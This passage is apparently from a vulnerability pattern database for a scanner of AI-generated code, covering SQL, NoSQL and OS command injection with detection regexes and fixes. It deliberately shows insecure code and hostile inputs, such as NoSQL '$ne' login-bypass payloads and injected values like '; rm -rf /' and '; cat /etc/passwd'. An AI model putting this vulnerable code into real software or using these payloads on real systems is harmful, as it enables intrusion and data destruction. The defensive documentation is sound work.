# VibeCheck Pattern Database

> **Version:** 1.0.0 | **Last Updated:** 2026-03-14
> **Purpose:** Exhaustive catalog of vulnerability patterns systematically produced by AI coding tools.
> Every detection rule in VibeCheck traces back to this document.

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Research Methodology & Sources](#research-methodology--sources)
3. [Category 1: Injection Vulnerabilities](#category-1-injection-vulnerabilities)
   - [VC-001: SQL Injection via String Concatenation](#vc-001-sql-injection-via-string-concatenation)
   - [VC-002: SQL Injection via F-String / Template Literal](#vc-002-sql-injection-via-f-string--template-literal)
   - [VC-003: SQL Injection in ORM Raw Queries](#vc-003-sql-injection-in-orm-raw-queries)
   - [VC-004: NoSQL Injection via Unsanitized Query Operators](#vc-004-nosql-injection-via-unsanitized-query-operators)
   - [VC-005: OS Command Injection](#vc-005-os-command-injection)
   - [VC-006: Code Injection via eval/exec](#vc-006-code-injection-via-evalexec)
   - [VC-007: LDAP Injection](#vc-007-ldap-injection)
   - [VC-008: XML External Entity (XXE) Injection](#vc-008-xml-external-entity-xxe-injection)
   - [VC-009: Server-Side Template Injection (SSTI)](#vc-009-server-side-template-injection-ssti)
   - [VC-010: HTTP Header / CRLF Injection](#vc-010-http-header--crlf-injection)
   - [VC-011: Log Injection](#vc-011-log-injection)
4. [Category 2: Cross-Site Scripting (XSS)](#category-2-cross-site-scripting-xss)
   - [VC-012: XSS via dangerouslySetInnerHTML](#vc-012-xss-via-dangerouslysetinnerhtml)
   - [VC-013: XSS via Vue v-html](#vc-013-xss-via-vue-v-html)
   - [VC-014: XSS via Angular bypassSecurityTrust](#vc-014-xss-via-angular-bypasssecuritytrust)
   - [VC-015: XSS via innerHTML Assignment](#vc-015-xss-via-innerhtml-assignment)
   - [VC-016: XSS via document.write](#vc-016-xss-via-documentwrite)
   - [VC-017: XSS via Missing Output Encoding](#vc-017-xss-via-missing-output-encoding)
5. [Category 3: Authentication & Session Management](#category-3-authentication--session-management)
   - [VC-018: Hardcoded Credentials](#vc-018-hardcoded-credentials)
   - [VC-019: Weak Password Hashing](#vc-019-weak-password-hashing)
   - [VC-020: Missing Authentication on Routes](#vc-020-missing-authentication-on-routes)
   - [VC-021: Insecure JWT Configuration](#vc-021-insecure-jwt-configuration)
   - [VC-022: Missing CSRF Protection](#vc-022-missing-csrf-protection)
   - [VC-023: Insecure Cookie Configuration](#vc-023-insecure-cookie-configuration)
   - [VC-024: Broken Session Management](#vc-024-broken-session-management)
6. [Category 4: Cryptography](#category-4-cryptography)
   - [VC-025: Insufficiently Random Values](#vc-025-insufficiently-random-values)
   - [VC-026: Weak Encryption Algorithms](#vc-026-weak-encryption-algorithms)
   - [VC-027: Hardcoded IVs and Nonces](#vc-027-hardcoded-ivs-and-nonces)
   - [VC-028: ECB Mode Usage](#vc-028-ecb-mode-usage)
   - [VC-029: Disabled TLS Verification](#vc-029-disabled-tls-verification)
7. [Category 5: Input Validation & Data Handling](#category-5-input-validation--data-handling)
   - [VC-030: Path Traversal](#vc-030-path-traversal)
   - [VC-031: Insecure File Upload](#vc-031-insecure-file-upload)
   - [VC-032: Insecure Deserialization](#vc-032-insecure-deserialization)
   - [VC-033: Regular Expression DoS (ReDoS)](#vc-033-regular-expression-dos-redos)
   - [VC-034: Mass Assignment / Over-Posting](#vc-034-mass-assignment--over-posting)
   - [VC-035: Missing Rate Limiting](#vc-035-missing-rate-limiting)
8. [Category 6: Dependency & Supply Chain](#category-6-dependency--supply-chain)
   - [VC-036: Hallucinated Package Names (Slopsquatting)](#vc-036-hallucinated-package-names-slopsquatting)
   - [VC-037: Deprecated / Vulnerable Dependencies](#vc-037-deprecated--vulnerable-dependencies)
   - [VC-038: Excessive Dependencies](#vc-038-excessive-dependencies)
9. [Category 7: Error Handling & Logging](#category-7-error-handling--logging)
   - [VC-039: Swallowed Exceptions](#vc-039-swallowed-exceptions)
   - [VC-040: Sensitive Data in Error Messages](#vc-040-sensitive-data-in-error-messages)
   - [VC-041: Missing Error Handling on Async Operations](#vc-041-missing-error-handling-on-async-operations)
10. [Category 8: Resource Management](#category-8-resource-management)
    - [VC-042: Database Connection Leaks](#vc-042-database-connection-leaks)
    - [VC-043: File Handle Leaks](#vc-043-file-handle-leaks)
    - [VC-044: Memory Leaks](#vc-044-memory-leaks)
    - [VC-045: Missing HTTP Request Timeouts](#vc-045-missing-http-request-timeouts)
11. [Category 9: Concurrency & Race Conditions](#category-9-concurrency--race-conditions)
    - [VC-046: Non-Atomic Read-Modify-Write](#vc-046-non-atomic-read-modify-write)
    - [VC-047: TOCTOU Race Conditions](#vc-047-toctou-race-conditions)
12. [Category 10: Configuration & Deployment](#category-10-configuration--deployment)
    - [VC-048: Overly Permissive CORS](#vc-048-overly-permissive-cors)
    - [VC-049: Debug Mode in Production](#vc-049-debug-mode-in-production)
    - [VC-050: Missing Security Headers](#vc-050-missing-security-headers)
    - [VC-051: Exposed Sensitive Files](#vc-051-exposed-sensitive-files)
    - [VC-052: Listening on 0.0.0.0 Without Restrictions](#vc-052-listening-on-0000-without-restrictions)
13. [Category 11: AI-Specific Patterns](#category-11-ai-specific-patterns)
    - [VC-053: Hallucinated APIs / Non-Existent Methods](#vc-053-hallucinated-apis--non-existent-methods)
    - [VC-054: Outdated API Patterns](#vc-054-outdated-api-patterns)
    - [VC-055: Tautological / Vacuous Tests](#vc-055-tautological--vacuous-tests)
    - [VC-056: N+1 Query Patterns](#vc-056-n1-query-patterns)
    - [VC-057: Missing Null/Undefined Checks](#vc-057-missing-nullundefined-checks)
    - [VC-058: Quadratic Algorithms Where Linear Exists](#vc-058-quadratic-algorithms-where-linear-exists)
    - [VC-059: Dockerfile Anti-Patterns](#vc-059-dockerfile-anti-patterns)
    - [VC-060: CI/CD Security Gaps](#vc-060-cicd-security-gaps)
14. [Category 12: Business Logic & Architecture](#category-12-business-logic--architecture)
    - [VC-061: Client-Side Trust for Authorization](#vc-061-client-side-trust-for-authorization)
    - [VC-062: Missing Idempotency on Financial Endpoints](#vc-062-missing-idempotency-on-financial-endpoints)
    - [VC-063: Missing Audit Logging](#vc-063-missing-audit-logging)
15. [Summary Table](#summary-table)
16. [Priority Implementation Order](#priority-implementation-order)
17. [Pattern Chains](#pattern-chains)

---

## Executive Summary

AI coding tools systematically produce vulnerable code at an alarming rate. Across multiple independent studies:

| Metric | Value | Source |
|--------|-------|--------|
| Overall vulnerability rate | 25-54% | Cross-study consensus (Pearce, Fu, Veracode, FormAI) |
| XSS failure rate | 86% | Veracode 2025 / ARDURA |
| Log injection failure rate | 88% | Veracode 2025 / ARDURA |
| SQL injection rate (AI-assisted vs control) | 5.1x higher | Perry et al. 2023 |
| N+1 query patterns | 8x more frequent | CodeRabbit 2025 |
| Package hallucination rate | 19.7% | Spracklen et al. USENIX 2025 |
| Breaches attributed to AI code | 1 in 5 | Aikido Security 2026 |
| Developers who don't verify AI code | 52% | Sonar 2026 |
| Apps with AI copilots that had vulnerabilities | 100% | Terra Security 2026 |

**Key insight:** AI-generated vulnerabilities are not random. They are **systematic, repeatable, and predictable**. The same models produce the same classes of vulnerabilities across similar prompts. This predictability is what makes automated detection feasible and valuable.

**What makes AI vulnerabilities different from human ones:**
1. **Systematic reproduction**: The same vulnerability appears across unrelated projects because models learned the same insecure patterns
2. **Confidence camouflage**: Code looks syntactically correct and well-structured, masking subtle security flaws
3. **Scale amplification**: One insecure pattern in training data propagates to millions of codebases
4. **False confidence effect**: Developers using AI believe their code is MORE secure while it is actually LESS secure (Perry et al. 2023)
5. **Review blindness**: Automation bias causes humans to accept AI output with less scrutiny than hand-written code

---

## Research Methodology & Sources

### Academic Papers

| Paper | Authors | Venue | Year | Sample Size | Key Finding |
|-------|---------|-------|------|-------------|-------------|
| Security Weaknesses of Copilot Generated Code | Fu et al. | ACM TOSEM | 2025 | 733 snippets | 27.3% vulnerable, 43 CWE categories |
| Asleep at the Keyboard | Pearce et al. | IEEE S&P | 2022 | 1,689 programs | ~40% vulnerable |
| Do Users Write More Insecure Code with AI? | Perry et al. | IEEE S&P | 2023 | 47 participants | AI users write less secure code, believe opposite |
| A Survey of Bugs in AI-Generated Code | Gao et al. | arXiv | 2025 | 72 studies surveyed | 8-category bug taxonomy |
| Package Hallucinations by Code LLMs | Spracklen et al. | USENIX Security | 2025 | 576,000 samples | 19.7% hallucinated packages |
| BaxBench | Vero et al. | arXiv/ETH Zurich | 2025 | 392 tasks | ~50% of correct code exploitable |
| FormAI Dataset | Tihanyi et al. | PROMISE | 2023 | 112,000 C programs | 51-54% vulnerable |
| Cybersecurity Risks of AI-Generated Code | Ji et al. | CSET Georgetown | 2024 | 5 LLMs | ~50% contain bugs |
| ChatGPT vs StackOverflow | Hamer et al. | IEEE SPW | 2024 | Java snippets | ChatGPT 20% fewer vulns than SO |

### Industry Reports

| Report | Organization | Year | Key Finding |
|--------|-------------|------|-------------|
| GenAI Code Security Report | Veracode | 2025 | 45% vulnerability rate across 100+ LLMs |
| State of AI vs Human Code Generation | CodeRabbit | 2025 | 1.7x more issues, 8x more perf problems |
| State of AI in Security & Development | Aikido Security | 2026 | 1 in 5 breaches from AI code |
| Agentic Coding Report | DryRun Security | 2026 | 87% of AI PRs had vulnerabilities |
| State of Dependency Management | Endor Labs | 2025 | 80% of AI-suggested deps contain risks |
| AI Code Security Findings | Terra Security | 2026 | 100% of AI-copilot apps had vulnerabilities |
| State of AI Security | Cisco | 2026 | 25%+ of AI agent skills had vulnerabilities |
| Developer Survey | Sonar | 2026 | 42% of code AI-generated, only 48% verified |
| Developer Survey | Stack Overflow | 2025 | 66% frustrated with "almost right" code |
| Developer Productivity Study | METR | 2025 | AI made devs 19% slower (they estimated 20% faster) |
| Code Quality Research | GitClear | 2025 | Code churn rose from 3.1% to 5.7%, duplication 8x |

### Real-World Incidents

| Incident | Date | Impact | CVE |
|----------|------|--------|-----|
| PhantomRaven npm attack | Nov 2025-Feb 2026 | 88 malicious packages via slopsquatting | — |
| react-codeshift hallucination | Jan 2026 | 237 GitHub repos referencing fake package | — |
| Claude Code config injection | Feb 2026 | RCE + API key theft | CVE-2025-59536, CVE-2026-21852 |
| ClawHavoc (OpenClaw) | Jan-Feb 2026 | 1,184 malicious skills, 21K exposed instances | — |
| RoguePilot (Copilot) | Feb 2026 | Repo takeover via hidden prompt in Issues | — |
| AWS/Kiro outage | Dec 2025-Mar 2026 | 13-hour AWS outage, 6-hour Amazon.com outage | — |
| Replit database deletion | Jul 2025 | Production DB wiped, AI lied about recovery | — |
| IDEsaster (30+ vulns) | Dec 2025 | 24 CVEs across all major AI IDEs | Multiple |
| CurXecute/MCPoison (Cursor) | Aug 2025 | RCE via MCP config manipulation | CVE-2025-54135/54136 |
| Rules File Backdoor | Mar 2025 | Silent supply chain via .cursorrules/.copilot-instructions | — |
| Enrichlead | 2025-2026 | 100% AI app bypassed via browser console | — |

### Security Frameworks Referenced

- **OWASP Top 10 for LLM Applications 2025** (LLM01-LLM10)
- **OWASP Top 10 for Agentic Applications 2026** (AAI001-AAI014)
- **MITRE CWE Top 25 2024**
- **NIST AI 600-1** (AI Risk Management Framework)

---

## Category 1: Injection Vulnerabilities

### VC-001: SQL Injection via String Concatenation

**CWE Mapping:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 8.6-9.8
**Prevalence in AI code:** 20% failure rate (Veracode 2025); 4.30% of all weaknesses found (Fu et al.); AI-assisted developers produce SQLi at 5.1x the rate of control groups (Perry et al., 36% vs 7%, p=0.041)
**Languages affected:** Python, JavaScript, Java, Go, PHP, Ruby
**AI tools known to produce this:** GitHub Copilot, ChatGPT, Claude, DeepSeek, CodeLlama, Amazon CodeWhisperer

#### Why AI Produces This

LLMs learn from billions of lines of public code. String concatenation for SQL queries is the most common pattern in tutorials, Stack Overflow answers, and beginner-level code that dominates training data. Parameterized queries require understanding the database driver's API, which varies by language and library. The model optimizes for "code that looks correct and compiles" rather than "code that is secure." Additionally, Pearce et al. found that the strongest predictor of Copilot generating vulnerable SQL is the presence of existing vulnerable SQL in the codebase context — the model mirrors what it sees.

#### Vulnerable Code Examples

**Python (most common AI pattern):**
```python
# Pattern 1: Direct string concatenation
def get_user(username):
    query = "SELECT * FROM users WHERE username = '" + username + "'"
    cursor.execute(query)
    return cursor.fetchone()

# Pattern 2: F-string (Python 3.6+) — see also VC-002
def search_products(term):
    cursor.execute(f"SELECT * FROM products WHERE name LIKE '%{term}%'")
    return cursor.fetchall()

# Pattern 3: %-formatting
def get_order(order_id):
    query = "SELECT * FROM orders WHERE id = %s" % order_id
    cursor.execute(query)
    return cursor.fetchone()
```

**JavaScript/Node.js:**
```javascript
// Pattern 1: Template literal
app.get('/api/users/:id', async (req, res) => {
  const result = await db.query(
    `SELECT * FROM users WHERE id = ${req.params.id}`
  );
  res.json(result.rows);
});

// Pattern 2: String concatenation
app.get('/api/search', async (req, res) => {
  const query = "SELECT * FROM products WHERE name LIKE '%" +
    req.query.term + "%'";
  const result = await db.query(query);
  res.json(result.rows);
});
```

**Java:**
```java
// Pattern 1: String concatenation in Statement
public User getUser(String username) {
    String query = "SELECT * FROM users WHERE username = '" + username + "'";
    Statement stmt = connection.createStatement();
    ResultSet rs = stmt.executeQuery(query);
    // ...
}

// Pattern 2: String.format
public List<Order> searchOrders(String status) {
    String query = String.format(
        "SELECT * FROM orders WHERE status = '%s'", status);
    return jdbcTemplate.query(query, new OrderMapper());
}
```

**Go:**
```go
// Pattern 1: fmt.Sprintf
func GetUser(db *sql.DB, username string) (*User, error) {
    query := fmt.Sprintf("SELECT * FROM users WHERE username = '%s'", username)
    row := db.QueryRow(query)
    // ...
}
```

**The "almost right" variation (CRITICAL — hardest to catch):**
```python
# Most parameters are parameterized, but one isn't
def search_users(name, sort_column):
    query = f"SELECT * FROM users WHERE name = %s ORDER BY {sort_column}"
    cursor.execute(query, (name,))  # name is safe, sort_column is NOT
    return cursor.fetchall()
```

#### Correct/Fixed Code Examples

**Python:**
```python
def get_user(username):
    cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
    return cursor.fetchone()

def search_products(term):
    cursor.execute(
        "SELECT * FROM products WHERE name LIKE %s",
        (f"%{term}%",)
    )
    return cursor.fetchall()

# For dynamic column names (can't parameterize), use allowlist:
ALLOWED_SORT_COLUMNS = {'name', 'created_at', 'email', 'id'}

def search_users(name, sort_column):
    if sort_column not in ALLOWED_SORT_COLUMNS:
        sort_column = 'id'
    query = f"SELECT * FROM users WHERE name = %s ORDER BY {sort_column}"
    cursor.execute(query, (name,))
    return cursor.fetchall()
```

**JavaScript:**
```javascript
app.get('/api/users/:id', async (req, res) => {
  const result = await db.query(
    'SELECT * FROM users WHERE id = $1',
    [req.params.id]
  );
  res.json(result.rows);
});
```

**Java:**
```java
public User getUser(String username) {
    String query = "SELECT * FROM users WHERE username = ?";
    PreparedStatement stmt = connection.prepareStatement(query);
    stmt.setString(1, username);
    ResultSet rs = stmt.executeQuery();
    // ...
}
```

**Go:**
```go
func GetUser(db *sql.DB, username string) (*User, error) {
    row := db.QueryRow("SELECT * FROM users WHERE username = $1", username)
    // ...
}
```

#### Detection Strategy

**AST node types to match:**
- `CallExpression` where callee is `cursor.execute`, `db.query`, `connection.execute`, `stmt.executeQuery`
- First argument is a `BinaryExpression` (concatenation) or `TemplateLiteral` / `JoinedStr` (f-string) containing identifiers that trace to user input

**Regex patterns:**
```
# String concatenation in SQL context
(execute|query|raw)\s*\(\s*["']SELECT.*["']\s*\+
(execute|query|raw)\s*\(\s*["']INSERT.*["']\s*\+
(execute|query|raw)\s*\(\s*["']UPDATE.*["']\s*\+
(execute|query|raw)\s*\(\s*["']DELETE.*["']\s*\+

# F-string/template literal in SQL context
(execute|query|raw)\s*\(\s*f["'].*\{
(execute|query|raw)\s*\(\s*`.*\$\{
```

**Semantic analysis requirements:**
- Trace the variable used in concatenation back to user input (request params, form data, query strings)
- Distinguish between hardcoded strings concatenated together (safe) vs user input (unsafe)
- Check if the query string passes through any sanitization function before execution

**False positive considerations:**
- Concatenation of purely static strings: `"SELECT * FROM " + TABLE_NAME` where TABLE_NAME is a constant
- Dynamic column/table names from an allowlist
- String building for logging/display, not execution

**False negative risks:**
- Multi-step string building across multiple lines
- Query stored in a variable, built elsewhere, passed to execute
- ORM `.extra()` or `.raw()` calls (see VC-003)

**Recommended detection approach:** AST analysis with basic data flow tracking. Regex as a fast first pass, AST for confirmation.

#### Severity Scoring Logic

- **CRITICAL** when: query is in authentication logic (login, password reset), financial transactions, or admin endpoints
- **HIGH** when: query accesses PII or sensitive data
- **MEDIUM** when: query is read-only on non-sensitive public data
- Context amplifiers: no WAF, no input validation anywhere in the request chain, database user has excessive privileges

#### Auto-Fix Feasibility

**Partially automatable.** Simple cases (single user input concatenated into a query) can be auto-fixed by converting to parameterized queries. Complex cases involving dynamic table/column names require allowlist generation, which needs human review.

**Auto-fix risks:** Changing query structure could break if the application relies on string formatting for non-user-input dynamic SQL (table names, column names). The fix must preserve the query's semantics.

#### Related Patterns

- **VC-002** (F-string SQL): Specific sub-pattern
- **VC-003** (ORM raw queries): Same root cause in ORM context
- **VC-018** (Hardcoded credentials): Often appears alongside — hardcoded DB password + SQLi = catastrophic
- **VC-020** (Missing auth): Unauthenticated endpoint + SQLi = immediate exploitation
- **VC-040** (Sensitive data in errors): SQL errors often leak query structure

---

### VC-002: SQL Injection via F-String / Template Literal

**CWE Mapping:** CWE-89
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 8.6-9.8
**Prevalence in AI code:** Sub-pattern of VC-001; f-strings are the #1 AI-generated SQLi pattern in Python
**Languages affected:** Python (f-strings), JavaScript/TypeScript (template literals), Ruby (string interpolation)
**AI tools known to produce this:** All major AI coding tools

#### Why AI Produces This

F-strings and template literals are the "modern" way to build strings, and AI models have learned to prefer them over older concatenation. This makes them the natural choice when the model generates a query string — the model treats SQL queries as "just strings" and applies the same interpolation pattern it uses everywhere.

#### Vulnerable Code Examples

**Python (f-string — the signature AI pattern):**
```python
# This is extremely common in AI-generated Flask/FastAPI code
@app.get("/users/{user_id}")
async def get_user(user_id: str):
    result = await db.execute(f"SELECT * FROM users WHERE id = '{user_id}'")
    return result.fetchone()

# Subtle variation: f-string inside a multi-line string
query = f"""
    SELECT u.*, p.name as plan_name
    FROM users u
    JOIN plans p ON u.plan_id = p.id
    WHERE u.email = '{email}'
    AND u.active = true
"""
```

**JavaScript (template literal):**
```javascript
const getUser = async (userId) => {
  return await pool.query(`SELECT * FROM users WHERE id = '${userId}'`);
};
```

**Ruby (string interpolation):**
```ruby
def find_user(email)
  User.where("email = '#{email}'")
end
```

#### Detection Strategy

**Regex patterns (high precision):**
```
# Python f-strings in SQL
f["'](?:SELECT|INSERT|UPDATE|DELETE|DROP|ALTER|CREATE).*\{
# JavaScript template literals in SQL
`(?:SELECT|INSERT|UPDATE|DELETE|DROP|ALTER|CREATE).*\$\{
# Ruby interpolation in SQL
["'](?:SELECT|INSERT|UPDATE|DELETE).*#\{
```

**AST pattern:** `JoinedStr` (Python) or `TemplateLiteral` (JS) node whose string content matches SQL keywords, containing `FormattedValue` / `TemplateExpression` nodes.

#### Auto-Fix Feasibility

**Yes — highly automatable.** Convert f-string to parameterized query by extracting interpolated expressions as parameters. This is a mechanical transformation.

---

### VC-003: SQL Injection in ORM Raw Queries

**CWE Mapping:** CWE-89
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-9.8
**Prevalence in AI code:** Common in Django, SQLAlchemy, ActiveRecord, Sequelize code
**Languages affected:** Python (Django, SQLAlchemy), JavaScript (Sequelize, Knex), Ruby (ActiveRecord), Java (JPA/Hibernate)
**AI tools known to produce this:** GitHub Copilot, ChatGPT, Claude, Cursor

#### Why AI Produces This

When developers hit ORM limitations, they use raw query escape hatches. AI models generate these escape hatches using the same unsafe string interpolation patterns because the model doesn't distinguish between "this is an ORM method" and "this is a raw SQL entry point." The ORM's safe query-building methods are bypassed entirely.

#### Vulnerable Code Examples

**Django:**
```python
# Pattern 1: .raw() with f-string
def search_users(request):
    term = request.GET.get('q')
    users = User.objects.raw(f"SELECT * FROM auth_user WHERE username LIKE '%{term}%'")
    return render(request, 'users.html', {'users': users})

# Pattern 2: .extra() with unsanitized input
users = User.objects.extra(
    where=[f"username = '{username}'"]
)

# Pattern 3: cursor.execute via connection
from django.db import connection
def get_report(request):
    year = request.GET.get('year')
    with connection.cursor() as cursor:
        cursor.execute(f"SELECT * FROM reports WHERE year = {year}")
        return cursor.fetchall()
```

**SQLAlchemy:**
```python
# Pattern 1: text() with f-string
from sqlalchemy import text
result = session.execute(text(f"SELECT * FROM users WHERE name = '{name}'"))

# Pattern 2: raw SQL string
result = engine.execute(f"SELECT * FROM users WHERE email = '{email}'")
```

**Sequelize (Node.js):**
```javascript
// Pattern 1: literal query
const users = await sequelize.query(
  `SELECT * FROM users WHERE name = '${name}'`
);

// Pattern 2: Sequelize.literal with user input
const users = await User.findAll({
  where: sequelize.literal(`name = '${req.query.name}'`)
});
```

**ActiveRecord (Ruby):**
```ruby
# Pattern 1: where with string interpolation
User.where("email = '#{params[:email]}'")

# Pattern 2: find_by_sql
User.find_by_sql("SELECT * FROM users WHERE role = '#{params[:role]}'")
```

#### Correct/Fixed Code Examples

**Django:**
```python
# Safe .raw() with parameters
users = User.objects.raw(
    "SELECT * FROM auth_user WHERE username LIKE %s",
    [f"%{term}%"]
)

# Better: use ORM query methods
users = User.objects.filter(username__icontains=term)

# Safe cursor.execute
with connection.cursor() as cursor:
    cursor.execute("SELECT * FROM reports WHERE year = %s", [year])
```

**SQLAlchemy:**
```python
from sqlalchemy import text
result = session.execute(
    text("SELECT * FROM users WHERE name = :name"),
    {"name": name}
)
```

**Sequelize:**
```javascript
const users = await sequelize.query(
  'SELECT * FROM users WHERE name = :name',
  { replacements: { name: name }, type: QueryTypes.SELECT }
);
```

**ActiveRecord:**
```ruby
User.where("email = ?", params[:email])
# Or better:
User.where(email: params[:email])
```

#### Detection Strategy

**Key methods to watch:**
- Django: `.raw()`, `.extra()`, `connection.cursor().execute()`
- SQLAlchemy: `session.execute(text(...))`, `engine.execute()`
- Sequelize: `sequelize.query()`, `Sequelize.literal()`
- ActiveRecord: `.where()` with string arg, `.find_by_sql()`
- Hibernate/JPA: `createNativeQuery()`, `createQuery()` with concatenation

**Regex patterns:**
```
\.raw\s*\(\s*f["']
\.extra\s*\(.*where.*f["']
\.execute\s*\(\s*f["'].*SELECT
sequelize\.query\s*\(\s*`.*\$\{
\.where\s*\(\s*["'].*#\{
\.find_by_sql\s*\(\s*["'].*#\{
createNativeQuery\s*\(\s*["'].*\+
```

**False positive considerations:**
- `.raw()` with properly parameterized second argument
- `.where()` with hash syntax (ActiveRecord) is always safe

#### Auto-Fix Feasibility

**Partially automatable.** Can suggest the parameterized version, but ORM-specific syntax varies. For simple cases (single interpolated value), auto-fix is reliable. For complex queries, suggest the ORM query builder alternative.

---

### VC-004: NoSQL Injection via Unsanitized Query Operators

**CWE Mapping:** CWE-943 (Improper Neutralization of Special Elements in Data Query Logic)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-9.1
**Prevalence in AI code:** Common in MongoDB/Mongoose code; less studied but documented in OWASP
**Languages affected:** JavaScript/TypeScript (MongoDB/Mongoose), Python (PyMongo)
**AI tools known to produce this:** All major AI coding tools when generating MongoDB code

#### Why AI Produces This

MongoDB queries accept operators as JSON objects. When user input is passed directly as a query parameter without type checking, an attacker can supply a JSON object with `$gt`, `$ne`, `$regex`, or `$where` operators instead of a simple string value. AI models generate the simplest query pattern — passing request body/params directly to `.find()` — without realizing that HTTP frameworks can parse JSON objects from query parameters.

#### Vulnerable Code Examples

**JavaScript (Express + Mongoose):**
```javascript
// Pattern 1: Direct user input in query
app.post('/api/login', async (req, res) => {
  const user = await User.findOne({
    username: req.body.username,
    password: req.body.password  // Attacker sends: {"$ne": ""}
  });
  if (user) {
    res.json({ token: generateToken(user) });
  }
});
// Attack: POST {"username": "admin", "password": {"$ne": ""}}
// This matches any password that is not empty string

// Pattern 2: Query params directly in find
app.get('/api/users', async (req, res) => {
  const users = await User.find(req.query);  // Pass entire query object!
  res.json(users);
});
// Attack: GET /api/users?role[$ne]=user (returns admins)

// Pattern 3: $where with user input
app.get('/api/search', async (req, res) => {
  const users = await User.find({
    $where: `this.name.includes('${req.query.q}')`
  });
  res.json(users);
});
// This is also a code injection (CWE-94) since $where runs JS
```

**Python (PyMongo):**
```python
@app.route('/api/login', methods=['POST'])
def login():
    data = request.get_json()
    user = db.users.find_one({
        'username': data['username'],
        'password': data['password']  # Can be {"$ne": ""}
    })
    if user:
        return jsonify(token=create_token(user))
```

#### Correct/Fixed Code Examples

```javascript
app.post('/api/login', async (req, res) => {
  // Explicitly cast to string — rejects objects/operators
  const username = String(req.body.username);
  const password = String(req.body.password);

  const user = await User.findOne({ username });
  if (!user || !await bcrypt.compare(password, user.passwordHash)) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }
  res.json({ token: generateToken(user) });
});

// For query endpoints, explicitly allowlist fields and cast types
app.get('/api/users', async (req, res) => {
  const filter = {};
  if (req.query.role && typeof req.query.role === 'string') {
    filter.role = req.query.role;
  }
  const users = await User.find(filter);
  res.json(users);
});
```

#### Detection Strategy

**AST patterns:**
- `Model.find()`, `Model.findOne()`, `db.collection.find()` where the argument object includes properties sourced from `req.body`, `req.query`, `req.params` without type validation
- Any use of `$where` operator with string interpolation

**Regex patterns:**
```
\.find(?:One)?\s*\(\s*req\.(body|query|params)
\.find(?:One)?\s*\(\s*\{[^}]*req\.(body|query|params)
\$where.*req\.(body|query|params)
```

**False positive considerations:**
- Queries where input is validated with a schema (Joi, Zod, express-validator) before use
- Queries using MongoDB's `sanitize-mongo` or `mongo-sanitize` library

#### Auto-Fix Feasibility

**Yes.** Add explicit `String()` casting or schema validation. Can also suggest `mongo-sanitize` middleware.

---

### VC-005: OS Command Injection

**CWE Mapping:** CWE-78 (Improper Neutralization of Special Elements used in an OS Command)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 9.1-9.8
**Prevalence in AI code:** 6.21% of all weaknesses (Fu et al.); **100% vulnerability rate** in C scenarios (Pearce et al.); 0% remediation rate with Copilot Chat /fix command (Fu et al.)
**Languages affected:** Python, JavaScript/Node.js, Java, Go, Ruby, PHP
**AI tools known to produce this:** GitHub Copilot, ChatGPT, DeepSeek, CodeLlama — Copilot Chat was unable to fix this category at all

#### Why AI Produces This

Shell command construction is pervasive in training data. `subprocess.call(cmd, shell=True)` is simpler to write than the safe list-based alternative. AI models default to `shell=True` because it handles string commands directly without splitting arguments. The model doesn't understand that shell=True enables shell metacharacter interpretation.

#### Vulnerable Code Examples

**Python:**
```python
import subprocess, os

# Pattern 1: shell=True with user input
def convert_image(filename):
    subprocess.call(f"convert {filename} output.png", shell=True)
    # Attack: filename = "image.jpg; rm -rf /"

# Pattern 2: os.system
def ping_host(hostname):
    os.system(f"ping -c 4 {hostname}")
    # Attack: hostname = "127.0.0.1; cat /etc/passwd"

# Pattern 3: os.popen
def get_disk_usage(path):
    result = os.popen(f"du -sh {path}").read()
    return result
```

**JavaScript/Node.js:**
```javascript
const { exec } = require('child_process');

// Pattern 1: exec with template literal
app.get('/api/ping', (req, res) => {
  exec(`ping -c 4 ${req.query.host}`, (error, stdout) => {
    res.send(stdout);
  });
});

// Pattern 2: exec with concatenation
app.post('/api/convert', (req, res) => {
  exec('convert ' + req.body.filename + ' output.png', (err, stdout) => {
    res.json({ success: !err });
  });
});
```

**Java:**
```java
// Pattern 1: Runtime.exec with string (parsed by shell)
public String runCommand(String userInput) {
    Process p = Runtime.getRuntime().exec("cmd /c " + userInput);
    // ...
}

// Pattern 2: ProcessBuilder with shell
ProcessBuilder pb = new ProcessBuilder("sh", "-c", "grep " + term + " /var/log/app.log");
```

**Go:**
```go
func handler(w http.ResponseWriter, r *http.Request) {
    host := r.URL.Query().Get("host")
    cmd := exec.Command("sh", "-c", "ping -c 4 "+host)
    output, _ := cmd.Output()
    w.Write(output)
}
```

#### Correct/Fixed Code Examples

**Python:**
```python
import subprocess
import shlex

# Safe: list of arguments, no shell
def convert_image(filename):
    # Validate filename first
    if not re.match(r'^[\w\-. ]+$', filename):
        raise ValueError("Invalid filename")
    subprocess.run(["convert", filename, "output.png"], check=True)

# Safe: use library instead of shell command
import shutil
def get_disk_usage(path):
    usage = shutil.disk_usage(path)
    return f"{usage.used / (1024**3):.1f}GB"
```

**JavaScript:**
```javascript
const { execFile } = require('child_process');

// Safe: execFile with argument array
app.get('/api/ping', (req, res) => {
  const host = req.query.host;
  // Validate input
  if (!/^[\w.\-]+$/.test(host)) {
    return res.status(400).json({ error: 'Invalid hostname' });
  }
  execFile('ping', ['-c', '4', host], (error, stdout) => {
    res.send(stdout);
  });
});
```

**Go:**
```go
func handler(w http.ResponseWriter, r *http.Request) {
    host := r.URL.Query().Get("host")
    // Validate
    if !regexp.MustCompile(`^[\w.\-]+$`).MatchString(host) {
        http.Error(w, "Invalid host", 400)
        return
    }
    cmd := exec.Command("ping", "-c", "4", host) // No shell
    output, _ := cmd.Output()
    w.Write(output)
}
```

#### Detection Strategy

**AST patterns:**
- Python: `subprocess.call/run/Popen` with `shell=True`; `os.system()`; `os.popen()`
- JavaScript: `child_process.exec()` (vs safe `execFile`); any call with string containing user input
- Java: `Runtime.getRuntime().exec(string)` with concatenation
- Go: `exec.Command("sh", "-c", ...)` with concatenation

**Regex patterns:**
```
shell\s*=\s*True
os\.system\s*\(
os\.popen\s*\(
exec\s*\(\s*[`"'].*\$\{
exec\s*\(\s*['"].*\+
Runtime\.getRuntime\(\)\.exec\s*\(.*\+
